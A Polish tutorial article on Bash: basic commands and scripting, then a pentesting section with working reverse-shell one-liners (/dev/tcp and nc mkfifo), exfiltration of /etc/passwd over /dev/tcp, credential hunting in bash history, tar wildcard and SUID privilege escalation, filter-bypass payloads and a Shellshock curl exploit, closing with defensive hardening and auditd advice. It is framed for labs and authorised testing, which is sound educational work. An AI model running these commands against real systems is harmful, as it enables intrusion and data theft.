---
title: "Bash: czym jest, komendy, skrypty i testy pentestowe"
description: "Bash od podstaw: czym jest, podstawowe komendy, skrypty z if, for i while, a potem reverse shell, błędy prowadzące do roota i bezpieczniejsze skrypty."
image: /bash-linux-guida-completa.webp
draft: false
date: 2027-01-01
categories:
  - linux
subcategories:
  - filesystem
tags:
  - bash
  - shell
  - linux
  - terminale
  - sysadmin
slug: bash
keyword: bash
ai_label: translated
---
**Bash to najpopularniejsza powłoka w systemie Linux: program, który czyta komendy wpisane w terminalu i je wykonuje.** Zaczynamy od podstawowych komend, a kończymy na pisaniu prawdziwych skryptów. Potem strona ofensywna: reverse shell, skrypty roota, które dają się wykorzystać, i filtry do obejścia w laboratorium. Na końcu pokazujemy, jak takie dziury zamknąć.

## Czym jest Bash?

Bash to program, który czyta polecenie, wykonuje je i pokazuje wynik. Jego pełna nazwa to **Bourne-Again Shell**. Takie programy nazywa się **powłokami** (shell), a Bash jest najczęściej używaną z nich w systemie Linux: masz go już zainstalowanego na Ubuntu, Debianie, [Kali Linux](/pl/artykuly/kali-linux/) i prawie wszędzie indziej.

Bash to także język. Polecenia, które wpisujesz ręcznie, możesz zapisać w pliku tekstowym, dodać warunki i pętle, a potem uruchomić wszystkie naraz. Taki plik to **skrypt Bash**.

### Różnica między terminalem, powłoką i Bashem

To trzy różne rzeczy, które otwierają się razem, dlatego ludzie je mylą:

![Od komendy, którą piszesz, do systemu, który ją wykonuje](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDM3NyIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7ZmxvdyZxdW90OywgWyZxdW90O1Rlcm1pbmFsIHwgT2tubywgdyBrdMOzcnltIHBpc3plc3ogaSBjenl0YXN6JnF1b3Q7LCAmcXVvdDtCYXNoIHwgUG93xYJva2E6IHJvenVtaWUga29tZW5kxJkgaSBqxIUgdXJ1Y2hhbWlhJnF1b3Q7LCAmcXVvdDtMaW51eCB8IFN5c3RlbSwga3TDs3J5IHVydWNoYW1pYSBwcm9ncmFtJnF1b3Q7XV0iPgogIDxkZWZzPgogICAgPG1hcmtlciBpZD0iYXJyb3ciIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZmZmZmYiLz4KICAgIDwvbWFya2VyPgogICAgPG1hcmtlciBpZD0iYXJyb3dSZWQiIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZjAxMDMiLz4KICAgIDwvbWFya2VyPgogIDwvZGVmcz4KICA8cmVjdCB3aWR0aD0iNTYwIiBoZWlnaHQ9IjM3NyIgZmlsbD0iIzZiMDAwMSIvPgogIDxyZWN0IHg9IjI0IiB5PSIyNCIgd2lkdGg9IjUxMiIgaGVpZ2h0PSI4MyIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iMjgwIiB5PSI2MiIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyNCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+MS4gVGVybWluYWw8L3RleHQ+CiAgPHRleHQgeD0iMjgwIiB5PSI4OCIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOSIgZm9udC13ZWlnaHQ9IjQwMCIgZmlsbD0iI2ZmZmZmZiI+T2tubywgdyBrdMOzcnltIHBpc3plc3ogaSBjenl0YXN6PC90ZXh0PgogIDxsaW5lIHgxPSIyODAiIHkxPSIxMDciIHgyPSIyODAiIHkyPSIxNDUiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjI0IiB5PSIxNDciIHdpZHRoPSI1MTIiIGhlaWdodD0iODMiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMTg1IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjI0IiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj4yLiBCYXNoPC90ZXh0PgogIDx0ZXh0IHg9IjI4MCIgeT0iMjExIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE5IiBmb250LXdlaWdodD0iNDAwIiBmaWxsPSIjZmZmZmZmIj5Qb3fFgm9rYTogcm96dW1pZSBrb21lbmTEmSBpIGrEhSB1cnVjaGFtaWE8L3RleHQ+CiAgPGxpbmUgeDE9IjI4MCIgeTE9IjIzMCIgeDI9IjI4MCIgeTI9IjI2OCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iMjQiIHk9IjI3MCIgd2lkdGg9IjUxMiIgaGVpZ2h0PSI4MyIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iMjgwIiB5PSIzMDgiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjQiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPjMuIExpbnV4PC90ZXh0PgogIDx0ZXh0IHg9IjI4MCIgeT0iMzM0IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE5IiBmb250LXdlaWdodD0iNDAwIiBmaWxsPSIjZmZmZmZmIj5TeXN0ZW0sIGt0w7NyeSB1cnVjaGFtaWEgcHJvZ3JhbTwvdGV4dD4KPC9zdmc+Cg==)

Terminal to ekran, powłoka to program, który Cię słucha, a Bash to jedna z możliwych powłok. Żeby sprawdzić, której używasz:

```bash
# Powłoka przypisana Twojemu użytkownikowi
echo $SHELL

# Wersja Basha
bash --version
```

### Czym się różni zsh od bash?

Bash to standard przy skryptach, zsh jest wygodniejszy do pracy ręcznej, a sh działa wszędzie, ale ma najmniej funkcji.

| Powłoka | Gdzie ją znajdziesz | Kiedy ma znaczenie |
| --- | --- | --- |
| Bash | Prawie każda dystrybucja Linux | Standardowy wybór do skryptów |
| sh | Wszędzie: na Ubuntu to dowiązanie do `dash` | Proste skrypty i zredukowane systemy |
| Zsh | macOS i Kali Linux | Wygodna do pracy ręcznej, z większą liczbą podpowiedzi |

Różnica, która naprawdę daje się we znaki, to ta między Bashem a `sh`. Tablice, podwójne nawiasy kwadratowe `[[ ]]` i połączenia z `/dev/tcp` w `dash` po prostu nie istnieją. Jeśli komenda skopiowana z poradnika wywala się bez powodu, to pewnie czyta ją `sh`: wpisz `bash` i spróbuj jeszcze raz.

Oh My Bash i Oh My Zsh to nie są inne powłoki. To zbiory motywów i skrótów, które dokładasz do tej, której już używasz.

### Git Bash i Bash na Windows

Na Windows masz dwie drogi, które służą do różnych rzeczy.

- **Git Bash** jest częścią Git for Windows. To emulacja: masz Gita i najczęstsze komendy, ale pracujesz cały czas na Windows. Dobrze sprawdza się przy repozytoriach i małych skryptach.
- **WSL** instaluje prawdziwego Linuksa wewnątrz Windows, domyślnie Ubuntu. To właściwy wybór, żeby nauczyć się Basha i narzędzi do bezpieczeństwa.

Żeby włączyć WSL, otwórz PowerShell jako administrator, uruchom tę komendę i zrestartuj komputer:

```powershell
wsl --install
```

### Git Bash download i pierwsze kroki

Pobierz Git for Windows ze strony `gitforwindows.org` albo zainstaluj go z poziomu PowerShell:

```powershell
winget install --id Git.Git -e --source winget
```

Potem otwórz **Git Bash** z menu Start albo kliknij folder prawym przyciskiem myszy. Na początku mylą dwie rzeczy: dyski zapisuje się inaczej, więc `C:\Users` staje się `/c/Users`, a do wklejania używa się Shift+Ins, nie Ctrl+V.

```bash
cd /c/Users
ls -la
git --version
```

Podczas testu na maszynie z Windows szukaj tej instalacji: zawiera `bash`, `ssh` i `curl`, prawdziwe programy, które firma już zatwierdziła.

## Podstawowe komendy Bash, od których zacząć

Dzięki nim poruszasz się po systemie, czytasz pliki i szukasz tego, czego potrzebujesz:

| Komenda | Co robi |
| --- | --- |
| `pwd` | Pokazuje, w którym folderze jesteś |
| `ls -la` | Wypisuje pliki, także ukryte, z uprawnieniami |
| `cd /etc` | Wchodzi do folderu |
| `cat file.txt` | Pokazuje zawartość pliku |
| `cp`, `mv`, `rm` | Kopiuje, przenosi, usuwa |
| `grep testo file.txt` | Szuka tekstu w pliku |
| `chmod +x script.sh` | Nadaje plikowi prawo do wykonania |
| `man bash` | Otwiera podręcznik Basha |

`rm` nie ma kosza: to, co usuniesz, przepada. Pełną listę znajdziesz w zestawieniu 100 najczęściej używanych komend Linuksa.

### Pipe i przekierowania: łączenie komend

**Pipe** (`|`) przekazuje wynik jednej komendy do następnej. **Przekierowanie** (`>`) zapisuje go do pliku. Trzy kanały mają numery: 0 to wejście, 1 to wynik, 2 to błędy.

```bash
# Tylko linie zawierające bash
cat /etc/passwd | grep bash

# Zapisuje wynik (nadpisuje plik)
ls > list.txt

# Dopisuje na końcu, bez kasowania
ls >> list.txt

# Wynik i błędy w tym samym pliku
ls /etc /missing > all.txt 2>&1

# Odrzuca komunikaty o błędach
find / -name "*.conf" 2>/dev/null
```

Do łączenia: `&&` uruchamia drugą komendę tylko wtedy, gdy pierwsza się powiedzie, `||` tylko wtedy, gdy się nie uda, a `;` zawsze.

## Bash scripting: jak napisać pierwszy skrypt?

Utwórz plik `hello.sh` z taką zawartością:

```bash
#!/bin/bash
# Wita wskazaną osobę
name="$1"
echo "Hello $name"
```

Pierwsza linia to **shebang** i mówi, jakim programem czytać plik: `/bin/bash` to ścieżka do Basha. Linie zaczynające się od `#` to komentarze. `$1` to pierwsze słowo, które wpiszesz po nazwie skryptu. Nadaj mu prawo do wykonania i uruchom:

```bash
chmod +x hello.sh
./hello.sh Marta
```

```text
Hello Marta
```

`./` jest potrzebne, bo Bash szuka programów tylko w folderach wymienionych w zmiennej `PATH`, a folder, w którym jesteś, zwykle tam nie jest.

### Zmienne, cudzysłowy i wejście

Zmienną tworzy się bez spacji wokół znaku równości, a czyta się ją z dolarem. Cudzysłowy decydują, jak ją potraktować:

```bash
name="Hackita"

# Wypisuje: Hello Hackita
echo "Hello $name"

# Wypisuje: Hello $name
echo 'Hello $name'

# Wynik komendy w zmiennej
today=$(date +%F)

# Pyta użytkownika skryptu o wartość
read -rp "Address: " ip
```

Przyzwyczaj się zawsze pisać `"$name"`, czyli w podwójnym cudzysłowie. Bez nich nazwa ze spacją zmienia się w dwie nazwy. W naszym teście `ls` na `report finale.txt` szukał dwóch różnych plików i nie znalazł żadnego. Niżej zobaczysz, że ten sam błąd może otworzyć atakującemu drzwi.

### Tablice w Bashu

Tablica to lista w jednej zmiennej. Elementy numeruje się od zera:

```bash
hosts=(web01 web02 db01)

# Pierwszy element: web01
echo "${hosts[0]}"

# Ile ich jest: 3
echo "${#hosts[@]}"

for host in "${hosts[@]}"; do
  echo "$host"
done
```

### Bash if, elif, else

Spacja za `[[` i przed `]]` jest obowiązkowa. To pierwsza rzecz do sprawdzenia, gdy `if` nie działa.

```bash
file="$1"

if [[ -f "$file" ]]; then
  echo "It is a file"
elif [[ -d "$file" ]]; then
  echo "It is a folder"
else
  echo "Not found"
fi
```

| Warunek | Zwraca prawdę, gdy |
| --- | --- |
| `-f` | Plik istnieje i jest zwykłym plikiem |
| `-d` | Istnieje i jest folderem |
| `-z` | Tekst jest pusty |
| `==` i `!=` | Teksty są takie same albo różne |
| `-eq`, `-gt`, `-lt` | Liczby: równe, większe, mniejsze |

### Pętle w Bashu: bash for loop, bash while loop i until

`for` wykonuje się dla każdego elementu, `while` dopóki warunek jest prawdziwy, a `until` aż warunek stanie się prawdziwy:

```bash
# Dziesięć powtórzeń
for i in {1..10}; do
  echo "$i"
done

# Każdy plik tekstowy w folderze
for f in *.txt; do
  echo "$f"
done

# Plik czytany linia po linii
while IFS= read -r host; do
  echo "$host"
done < hosts.txt

# Aż do zera
n=3
until [[ $n -eq 0 ]]; do
  n=$((n-1))
done
```

Nie pisz `for f in $(ls *.txt)`: plik ze spacją w nazwie zostanie rozbity na dwa. Samo `*.txt` po prostu działa poprawnie.

### Bash functions: funkcje w Bashu

Funkcja nadaje nazwę grupie komend. W środku `$1` to pierwsza wartość, którą jej przekazujesz, a `local` ogranicza zmienną do wnętrza funkcji:

```bash
greet() {
  local name="$1"
  echo "Hello $name"
}

greet Marta
```

### Zatrzymać się przy błędach: set, trap i exit code

Każda komenda kończy się liczbą, **exit code**: 0 znaczy sukces, wszystko inne to problem. Odczytasz ją przez `echo $?`. Domyślnie Bash działa dalej nawet po błędzie. Te linie na początku skryptu zmuszają go do ostrożności:

```bash
#!/bin/bash
set -euo pipefail

tmp=$(mktemp)
trap 'rm -f "$tmp"' EXIT
```

- `-e` przerywa skrypt na pierwszej komendzie, która się nie uda, z wyjątkami, takimi jak komendy w `if`.
- `-u` przerywa skrypt, gdy użyjesz zmiennej, która nie istnieje.
- `pipefail` wychwytuje błędy w środku pipe: bez tego `false | true` kończy się sukcesem.
- `trap ... EXIT` usuwa plik tymczasowy bez względu na wynik.

Zanim uruchomisz skrypt, przepuść go przez **ShellCheck** za pomocą `shellcheck script.sh`: sam znajdzie brakujące cudzysłowy. Żeby zobaczyć każdą linijkę w trakcie wykonania, użyj `bash -x script.sh`.

## Bash w penetration teście

Na przejętym serwerze Linux Bash prawie zawsze jest, a sam fakt jego istnienia nie uruchamia alarmów. Dlatego to pierwsze narzędzie atakującego: MITRE opisuje go jako technikę T1059.004. Poniższe komendy są przeznaczone do laboratoriów, CTF i testów autoryzowanych na piśmie.

### Reverse shell w Bashu

W **reverse shell** to maszyna ofiary łączy się z Twoją. Działa często, bo firewalle uważniej pilnują ruchu przychodzącego niż wychodzącego.

![Reverse shell: to ofiara otwiera połączenie](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDMyMCIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDtBdGFrdWrEhWN5IHwgWmFhdGFrb3dhbnkgc2Vyd2VyJnF1b3Q7LCAmcXVvdDshIDIgJmd0OyAxIHwgT3R3aWVyYSBwb8WCxIVjemVuaWUgZG8gYXRha3VqxIVjZWdvJnF1b3Q7LCAmcXVvdDsxICZndDsgMiB8IFd5c3nFgmEga29tZW5kxJksIG5hIHByenlrxYJhZCBpZCZxdW90OywgJnF1b3Q7MiAmZ3Q7IDEgfCBad3JhY2Egd3luaWsmcXVvdDtdXSI+CiAgPGRlZnM+CiAgICA8bWFya2VyIGlkPSJhcnJvdyIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmZmZmZiIvPgogICAgPC9tYXJrZXI+CiAgICA8bWFya2VyIGlkPSJhcnJvd1JlZCIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmMDEwMyIvPgogICAgPC9tYXJrZXI+CiAgPC9kZWZzPgogIDxyZWN0IHdpZHRoPSI1NjAiIGhlaWdodD0iMzIwIiBmaWxsPSIjNmIwMDAxIi8+CiAgPGxpbmUgeDE9IjE0NiIgeTE9Ijc1IiB4Mj0iMTQ2IiB5Mj0iMzA4IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMSIgc3Ryb2tlLWRhc2hhcnJheT0iNiw0Ii8+CiAgPGxpbmUgeDE9IjQxNCIgeTE9Ijc1IiB4Mj0iNDE0IiB5Mj0iMzA4IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMSIgc3Ryb2tlLWRhc2hhcnJheT0iNiw0Ii8+CiAgPHJlY3QgeD0iOTQuNDY3NCIgeT0iODkiIHdpZHRoPSIzNzEuMDY1IiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMTExIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmYwMTAzIj4xLiBPdHdpZXJhIHBvxYLEhWN6ZW5pZSBkbyBhdGFrdWrEhWNlZ288L3RleHQ+CiAgPGxpbmUgeDE9IjQxNCIgeTE9IjEzOCIgeDI9IjE1MCIgeTI9IjEzOCIgc3Ryb2tlPSIjZmYwMTAzIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3dSZWQpIi8+CiAgPHJlY3QgeD0iMTA0LjI5IiB5PSIxNjIiIHdpZHRoPSIzNTEuNDIiIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMjgwIiB5PSIxODQiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjIuIFd5c3nFgmEga29tZW5kxJksIG5hIHByenlrxYJhZCBpZDwvdGV4dD4KICA8bGluZSB4MT0iMTQ2IiB5MT0iMjExIiB4Mj0iNDEwIiB5Mj0iMjExIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIxODkuODA0IiB5PSIyMzUiIHdpZHRoPSIxODAuMzkxIiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMjU3IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj4zLiBad3JhY2Egd3luaWs8L3RleHQ+CiAgPGxpbmUgeDE9IjQxNCIgeTE9IjI4NCIgeDI9IjE1MCIgeTI9IjI4NCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iMjAiIHk9IjI0IiB3aWR0aD0iMjUyIiBoZWlnaHQ9IjUxIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIxNDYiIHk9IjU2LjUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPkF0YWt1asSFY3k8L3RleHQ+CiAgPHJlY3QgeD0iMjg4IiB5PSIyNCIgd2lkdGg9IjI1MiIgaGVpZ2h0PSI1MSIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iNDE0IiB5PSI1Ni41IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjIwIiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj5aYWF0YWtvd2FueSBzZXJ3ZXI8L3RleHQ+Cjwvc3ZnPgo=)

Najpierw uruchom nasłuch, potem na celu uruchom drugą linię:

```bash
# Na Twojej maszynie
nc -lvnp <PORT>

# Na celu
bash -c 'bash -i >& /dev/tcp/<IP>/<PORT> 0>&1'
```

```text
Listening on 0.0.0.0 4444
Connection received on 127.0.0.1 38740
bash: no job control in this shell
prova@vm:~$ id
uid=30033(prova) gid=30033(prova) groups=30033(prova)
```

`/dev/tcp` to nie plik: to Bash, widząc taką ścieżkę, sam otwiera połączenie. `>&` wysyła tam wyniki i błędy, `0>&1` odbiera stamtąd komendy. Zewnętrzny `bash -c` jest potrzebny, bo często komendę czyta `sh`, który odpowiada tak:

```text
sh: 1: cannot create /dev/tcp/127.0.0.1/8099: Directory nonexistent
```

Jeśli Basha nie ma, ale jest `nc`, użyj nazwanego pipe'a:

```bash
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <IP> <PORT> >/tmp/f
```

Jeśli nic nie przychodzi, spróbuj portu, który zwykle może wychodzić na zewnątrz, na przykład 443 lub 80.

### Ustabilizuj shell (TTY)

Świeżo otrzymany shell jest niewygodny: Ctrl+C go zamyka, `su` czasem nie chce się uruchomić, a strzałki nie działają. Brakuje mu **TTY**, czyli prawdziwego terminala. Daj mu go tak:

1. Na celu: `python3 -c 'import pty; pty.spawn("/bin/bash")'`. Bez Pythona: `script /dev/null -qc /bin/bash`.
2. Naciśnij Ctrl+Z, żeby wstrzymać shell i wrócić na swoją maszynę.
3. Na swojej maszynie: `stty raw -echo; fg`. Naciśnij Enter.
4. Na celu: `export TERM=xterm-256color`, a potem `stty rows <ROWS> columns <COLUMNS>` z liczbami, które `stty size` podaje w drugim terminalu na Twojej maszynie.

### Porty i pliki bez instalowania czegokolwiek

Na maszynie docelowej zwykle nie ma [Nmapa](/pl/artykuly/nmap/). Bash sam potrafi sprawdzić port i wysłać plik:

```bash
# Otwarte porty na maszynie wewnętrznej
for p in 22 80 443 445 3306 8080; do
  timeout 1 bash -c "echo > /dev/tcp/<IP>/$p" 2>/dev/null && echo "$p open"
done

# Na Twojej maszynie: odbierasz
nc -lvnp <PORT> > loot.txt

# Na celu: wysyłasz
cat /etc/passwd > /dev/tcp/<IP>/<PORT>
```

Transfer idzie bez szyfrowania. W prawdziwym teście dane klienta kopiuje się tylko wtedy, gdy przewiduje to kontrakt, i to zaszyfrowane.

### Czego szukać po uzyskaniu dostępu

Trzy szybkie sprawdzenia przed uruchomieniem głośnych narzędzi:

```bash
# Hasła zapisane w linii komend
grep -Ein "pass|-p|ssh |token|key" ~/.bash_history

# Skrypt, który możesz modyfikować
find / -type f -name "*.sh" -writable 2>/dev/null

# Co możesz uruchomić jako root
sudo -l
find / -perm -4000 -type f 2>/dev/null
```

Historia poleceń jest często najkrótszą drogą. W naszym przykładzie z laboratorium:

```text
2:mysql -u root -pEstate2024 clienti
3:ssh deploy@10.0.0.7
```

Hasło i kolejny serwer do sprawdzenia. Dokładniejsze przeszukiwanie to już enumeracja Linuksa albo narzędzie LinPEAS.

### Od złego skryptu do roota

Kiedy root uruchamia skrypt, z `sudo` albo z zadania cron, każdy błąd w nim to możliwa eskalacja. Czytaj go, szukając tych sześciu rzeczy. Wszystkie sprawdziliśmy na Bash 5.2:

| Co znajdziesz | Co z tym robisz |
| --- | --- |
| `[[ $SECRET == $input ]]` bez cudzysłowów | Wpisz `*` jako hasło i wchodzisz |
| `eval` z Twoją wartością | Dopisz `; id` i zostanie wykonane |
| `[[ "$n" -eq 0 ]]` z Twoją wartością | `a[$(id >&2)]` wykonuje `id` |
| Komenda bez pełnej ścieżki | Wstaw swoją do folderu, który jest wcześniej w `PATH` |
| `tar czf backup.tgz *` w folderze, w którym możesz pisać | Tworzysz pliki o nazwach, które `tar` czyta jako opcje |
| Skrypt, który możesz modyfikować | Dopisz linię i czekasz |

Pierwszy punkt zasługuje na uwagę, bo wygląda na poprawny kod:

```bash
#!/bin/bash
read -rsp "Password: " input; echo
if [[ $SECRET == $input ]]; then
  echo "access granted"
fi
```

W `[[ ]]` to, co stoi po prawej stronie `==` bez cudzysłowów, jest wzorcem, a `*` znaczy „cokolwiek”. Z `*` weszliśmy. Jest gorzej: `S*` przechodzi, a `A*` nie, więc testując jedną literę naraz, odzyskujesz całe hasło. Na to pomagają dwa cudzysłowy: `"$input"`.

W przypadku wildcarda w `tar` wykonaj to w folderze, z którego root zrobi kopię:

```bash
echo 'id > /tmp/proof.txt' > run.sh
echo > '--checkpoint=1'
echo > '--checkpoint-action=exec=bash run.sh'
```

Bash zamienia `*` na nazwy plików, a `tar` bierze dwie z tych nazw za opcje. Jeśli skrypt używa `./*`, sztuczka nie zadziała. Pozostałe drogi znajdziesz w poradniku o privilege escalation na Linuksie.

### Bash z SUID i sudo

**SUID** to uprawnienie, które uruchamia program z prawami jego właściciela. Jeśli `bash` ma je i należy do roota, wystarczy to:

```bash
# Bash z SUID
bash -p

# Bash dozwolony przez sudo
sudo bash
```

```text
uid=30033(prova) gid=30033(prova) euid=0(root) groups=30033(prova)
```

Ważne jest `euid=0`: działasz jako root. Bez `-p` Bash sam rezygnuje z tych praw i zostajesz tym samym użytkownikiem. To typowy błąd tych, którzy znajdą właściwy plik i myślą, że nie działa. Inne programy, które można wykorzystać, opisuje GTFOBins.

### Obchodzenie filtrów command injection

Jeśli strona przekazuje Twój tekst do shella, ale blokuje spacje albo pewne słowa, Bash przyjmuje wiele form tej samej komendy:

```bash
cat${IFS}/etc/passwd
{cat,/etc/passwd}
cat</etc/passwd
c'a't /etc/passwd
w\ho\ami
echo <BASE64> | base64 -d | bash
```

`${IFS}` zawiera spację, a cudzysłowy i ukośniki wsteczne znikają przed wykonaniem. Dla obrońców lekcja jest jasna: lista zakazanych słów nie wystarczy. Tekst użytkownika nie może trafić do shella.

### Wyjście z ograniczonej powłoki (rbash)

`rbash` to Bash z zakazami: bez `cd`, bez `/` w nazwach komend, bez przekierowań. Sprawdź za pomocą `compgen -c` i `echo $PATH`, co masz do dyspozycji. Jeśli wśród dozwolonych komend jest inna powłoka, zakazy się kończą:

```bash
bash

# Od razu przy logowaniu SSH
ssh user@<IP> -t "bash --noprofile"
```

To samo dotyczy programów, które w środku otwierają shell, jak `vim` albo `less`.

### Shellshock (CVE-2014-6271)

Do wersji 4.3 Bash wykonywał ukryte komendy doklejone na końcu zmiennej środowiskowej. Wystarczyła strona CGI (dawny sposób, w jaki skrypt odpowiadał na zapytania strony), żeby przejąć serwer. Dziś spotkasz to w urządzeniach, których nikt nie aktualizuje, i w CTF.

```bash
# Sprawdzenie na maszynie: jeśli wypisze VULNERABLE, to jest podatny
env x='() { :;}; echo VULNERABLE' bash -c 'echo test'

# Sprawdzenie zdalne
nmap -sV -p 80 --script http-shellshock --script-args uri=/cgi-bin/status.sh <IP>

# Wykonanie komendy
curl -H 'User-Agent: () { :; }; echo; /usr/bin/id' http://<IP>/cgi-bin/status.sh
```

Na aktualnej wersji pierwsza komenda wypisze tylko `test`.

## Obrona: bezpieczne skrypty i kontrola

Prawie wszystkie ataki opisane wyżej zaczynają się od skryptu napisanego w pośpiechu. W skryptach działających jako root stosuj te zasady:

- **Cudzysłowy wokół każdej zmiennej**, także po prawej stronie `==`.
- **Żadnego `eval`** z wartościami spoza skryptu.
- **Sprawdzaj liczby** przed użyciem: `case "$n" in ""|*[!0-9]*) exit 1;; esac`.
- **Pełne ścieżki** do komend albo `PATH=/usr/bin:/bin` na początku skryptu.
- **`./*` zamiast `*`**, gdy przekazujesz pliki do komendy.
- **Uprawnienia**: skrypt i folder mają należeć do roota i być modyfikowalne tylko przez roota.
- **Hasła poza skryptami** i poza linią komend, bo z linii komend trafiają do historii i na listę procesów.

Szukaj też plików SUID, których nie rozpoznajesz: kopia `bash` z tym uprawnieniem to otwarte drzwi. Sprawdź też `~/.bashrc`: dopisana tam linia odpala się przy każdym nowym interaktywnym shellu, a to prosty sposób, żeby zostać w systemie.

### Co sprawdzać w logach

Historia Basha nie jest dowodem. Użytkownik może ją wyłączyć albo wyczyścić, a przy `HISTCONTROL=ignorespace` wystarczy spacja przed komendą, żeby nie zostawić śladu. Potrzebujesz czegoś, czego użytkownik nie kontroluje, na przykład `auditd`. Ta reguła rejestruje każdy program uruchomiony przez użytkownika serwera WWW (33 na Debianie i Ubuntu):

```bash
sudo auditctl -a always,exit -F arch=b64 -S execve -F uid=33 -k web
sudo ausearch -k web -i
```

- **Shell uruchomiony przez serwer WWW**: `www-data`, który odpala `bash` albo `sh`, trzeba od razu wyjaśnić.
- **Bash z otwartym połączeniem na zewnątrz**: zwykle takiego nie otwiera. To oznaka reverse shella.
